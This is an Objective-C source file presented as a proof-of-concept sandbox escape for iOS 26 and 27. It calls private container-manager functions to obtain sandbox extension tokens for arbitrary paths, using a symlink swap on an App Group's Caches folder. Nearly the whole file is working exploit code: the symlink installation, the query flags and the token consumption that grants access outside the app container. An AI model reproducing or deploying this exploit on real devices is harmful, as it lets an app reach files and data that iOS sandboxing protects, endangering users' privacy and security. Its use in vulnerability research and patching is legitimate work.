






/*
     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
     Copyright (C) 2026 Taj C (forcequit)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include "worse_query.h"

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

typedef struct {
    container_query_create_fn query_create;
    container_query_set_class_fn query_set_class;
    container_query_set_identifiers_fn query_set_group_identifiers;
    container_query_set_flags_fn query_set_flags;
    container_query_set_part_fn query_set_part;
    container_query_get_single_result_fn query_get_single_result;
    container_query_free_fn query_free;
    container_copy_sandbox_token_fn copy_sandbox_token;
    sandbox_extension_consume_fn consume_extension;
} WQContainerAPI;

static WQContainerAPI *wq_container_api(void) {
    static WQContainerAPI api;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!mgr) return;
        api.query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
        api.query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
        api.query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
        api.query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
        api.query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
        api.query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
        api.query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
        api.copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
        api.consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    });
    return &api;
}

static NSString *wq_caches_path(NSString *group, NSString **libraryOut, NSString **backupOut) {
    NSURL *groupRoot = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:group];
    if (!groupRoot) return nil;
    NSString *library = [groupRoot.path stringByAppendingPathComponent:@"Library"];
    if (libraryOut) *libraryOut = library;
    if (backupOut) *backupOut = [library stringByAppendingPathComponent:@".Caches.wq_backup"];
    return [library stringByAppendingPathComponent:@"Caches"];
}



static void clean_symlink(NSString *group) {
    if (group == NULL) return;
    NSFileManager *files = [NSFileManager defaultManager];
    NSString *library = nil, *backup = nil;
    NSString *caches = wq_caches_path(group, &library, &backup);
    if (!caches) return;

    struct stat st;
    BOOL isLink = lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode);
    if (isLink) unlink(caches.fileSystemRepresentation);

    BOOL backupExists = [files fileExistsAtPath:backup];
    BOOL cachesExists = [files fileExistsAtPath:caches];
    if (backupExists && !cachesExists) {
        NSError *error = nil;
        if (![files moveItemAtPath:backup toPath:caches error:&error]) {
            NSLog(NSLocalizedString(@"[WorseQuery] Не удалось восстановить Caches App Group: %@", nil), error);
        }
    } else if (!backupExists && !cachesExists) {
        [files createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    }
}

static BOOL install_symlink(NSString *group, NSString *target) {
    NSFileManager *files = [NSFileManager defaultManager];
    NSString *library = nil, *backup = nil;
    NSString *caches = wq_caches_path(group, &library, &backup);
    if (!caches) return NO;


    clean_symlink(group);
    if (![files createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:nil]) return NO;

    if ([files fileExistsAtPath:caches]) {
        if ([files fileExistsAtPath:backup]) return NO;
        NSError *error = nil;
        if (![files moveItemAtPath:caches toPath:backup error:&error]) {
            NSLog(NSLocalizedString(@"[WorseQuery] Не удалось сохранить Caches App Group: %@", nil), error);
            return NO;
        }
    }

    if (![files createSymbolicLinkAtPath:caches withDestinationPath:target error:nil]) {
        clean_symlink(group);
        return NO;
    }
    return YES;
}


static int64_t worse_query_locked(NSString *target, NSString *group, bool alt_flags, bool create_dir) {

    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;
    }
    


    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (!groupRoot) return -1;
    

    WQContainerAPI *api = wq_container_api();
    container_query_create_fn query_create = api->query_create;
    container_query_set_class_fn query_set_class = api->query_set_class;
    container_query_set_identifiers_fn query_set_group_identifiers = api->query_set_group_identifiers;
    container_query_set_flags_fn query_set_flags = api->query_set_flags;
    container_query_set_part_fn query_set_part = api->query_set_part;
    container_query_get_single_result_fn query_get_single_result = api->query_get_single_result;
    container_query_free_fn query_free = api->query_free;
    container_copy_sandbox_token_fn copy_sandbox_token = api->copy_sandbox_token;
    sandbox_extension_consume_fn consume_extension = api->consume_extension;
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        return -2;
    }
    

    void *query = query_create();
    if (!query) {
        return -3;
    }
    

    xpc_object_t identifier;
    query_set_class(query, 7);
    identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3);
    if (alt_flags) {
        query_set_flags(query, 0x0000000800000000ULL);
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }
    

    if (!install_symlink(group, target)) {
        query_free(query);
        return -4;
    }
    

    void *result = query_get_single_result(query);
    if (!result) {
        query_free(query);
        clean_symlink(group);
        return -5;
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        query_free(query);
        clean_symlink(group);
        return -6;
    }
    

    int64_t handle = consume_extension(token);
    query_free(query);
    free(token);
    clean_symlink(group);
    
    return handle;
}

int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    static NSLock *operationLock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ operationLock = [NSLock new]; });
    [operationLock lock];
    int64_t result = worse_query_locked(target, group, alt_flags, create_dir);
    [operationLock unlock];
    return result;
}


void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    static sandbox_extension_release_fn release_extension;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    });
    if (release_extension) release_extension(handle);
}
